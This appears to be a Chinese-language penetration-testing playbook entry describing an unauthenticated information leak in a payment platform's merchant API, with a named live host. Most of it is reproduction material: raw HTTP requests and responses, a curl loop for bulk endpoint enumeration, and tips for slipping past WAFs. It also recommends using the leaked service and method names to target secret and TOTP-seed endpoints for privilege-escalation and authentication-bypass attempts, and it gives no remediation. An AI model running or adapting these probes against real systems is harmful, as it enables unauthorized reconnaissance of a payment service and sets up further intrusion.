# hubpay 商户 API 参数绑定先于鉴权 → 未认证泄露内部微服务/端点类名与参数契约

## 一句话
`edge-api.<域名>` 的 `/api/v1/mch/**` 在**未认证**前提下先做 query 参数绑定、后走鉴权，
参数缺失时把 ServiceComb 原始异常回给调用方 → 零凭据枚举内部微服务名、Endpoint 实现类、方法名与完整必填参数。

## 前置条件
- 目标为 hubpay / hub2p 系支付平台边缘 API（域名形态 `edge-api.<主域>`，边缘网关 → ServiceComb 微服务）
- `/api/v1/mch/**` 商户接口公网可达；HTTPS 可直连
- **零凭据**：不需要 Cookie / Bearer / APIKey / 签名头
- 有系统代理必须 `--noproxy '*'`，HTTP 版本用 `--http1.1`；串行 ≥1.1s，只发 GET

## 复现（三态差分，三步定生死）

### ① 缺参探测 —— 命中即可拿到实现信息
```http
GET /api/v1/mch/mch_app/getAppSecret?id=1 HTTP/1.1
Host: <EDGE_HOST>
User-Agent: <ARTEX_UA>
Accept: application/json
```
```http
HTTP/1.1 400 Bad Request

{"message":"Parameter is not valid for operation [mch-service.MchAppWebEndpoint.getAppSecret]. Parameter is [googleCode]. Processor is [query]. Message is [InvocationException: code=400;msg=CommonExceptionData [message=Parameter googleCode is required.]]}"}
```
泄露项：微服务名 `mch-service`、Endpoint 实现类 `MchAppWebEndpoint`、方法 `getAppSecret`、
缺失参数 `googleCode`、参数处理器 `query`、框架异常格式 `InvocationException/CommonExceptionData`。

### ② 逐参数补齐 —— 枚举完整必填参数契约
```http
GET /api/v1/mch/mch_app/getAppSecret?googleCode=123456 HTTP/1.1
Host: <EDGE_HOST>
```
```http
HTTP/1.1 400 Bad Request

{"message":"Parameter is not valid for operation [mch-service.MchAppWebEndpoint.getAppSecret]. Parameter is [id]. Processor is [query]. Message is [InvocationException: code=400;msg=CommonExceptionData [message=Parameter id is required.]]}"}
```
说明参数校验按序推进：每次补一个，就会吐出下一个必填参数名。

### ③ 参数齐备 —— 只回鉴权失败（证明鉴权未被绕过）
```http
GET /api/v1/mch/mch_app/getAppSecret?id=1&googleCode=123456 HTTP/1.1
Host: <EDGE_HOST>
```
```http
HTTP/1.1 401 Unauthorized

{"code":10004,"msg":"您未登录或登录已失效","data":null}
```

## 判据
| 现象 | 结论 |
|---|---|
| 400 + `Parameter is not valid for operation [svc.Class.method]` | **命中**：该端点未认证可达且泄露实现信息 |
| 400 + `Parameter [X] is required` | 契约可逐个补齐，X 为下一个必填参数 |
| 参数齐备后 401 / `code:10004` | 参数绑定先于鉴权；**鉴权正常，本端点不能升级为越权** |

## 可复用价值
- 无认证拿到内部微服务清单与端点/方法命名，直接喂给后续的参数爆破、越权（BFLA）、认证绕过验证
- 方法名往往语义直白（`getAppSecret`、`getGoogleSecret`），可据此优先挑「密钥/TOTP 种子/配置类」端点做定向验证

## 批量扩面
```
for p in $(cat mch_paths.txt); do
  curl -sS --noproxy '*' --http1.1 -o /dev/null -w "%{http_code} $p\n" \
    "https://<EDGE_HOST>/api/v1/mch/$p"
  sleep 1.2
done
# 回 400 且正文含 "operation [" 的，逐个抄出 svc.Class.method 与参数名
```

## 失败常见原因
1. 边缘/网关把 400 错误体换成自定义 HTML → 错误体被前置改写，不代表端点不存在
2. 统一 SPA 兜底或 404 → `/api/v1/mch/...` 前缀猜错，或该服务名不在 mch 命名空间
3. 走系统代理拿到代理自身错误页（假 400/假 401）→ 必须 `--noproxy '*'`
4. HTTP/2 或默认 UA 被 WAF 拦 → `--http1.1` + 浏览器 UA
5. 换端点后报错格式不同（不同服务可能有各自的参数校验/异常处理器）→ 需按端点单独采集

## 实例备注
本条实测实例：`https://edge-api.hub2p.com`，端点 `/api/v1/mch/mch_app/getAppSecret`，
2026-11-19 零凭据复现三态；该端点最终返回 401，仅作信息泄露面定级 low。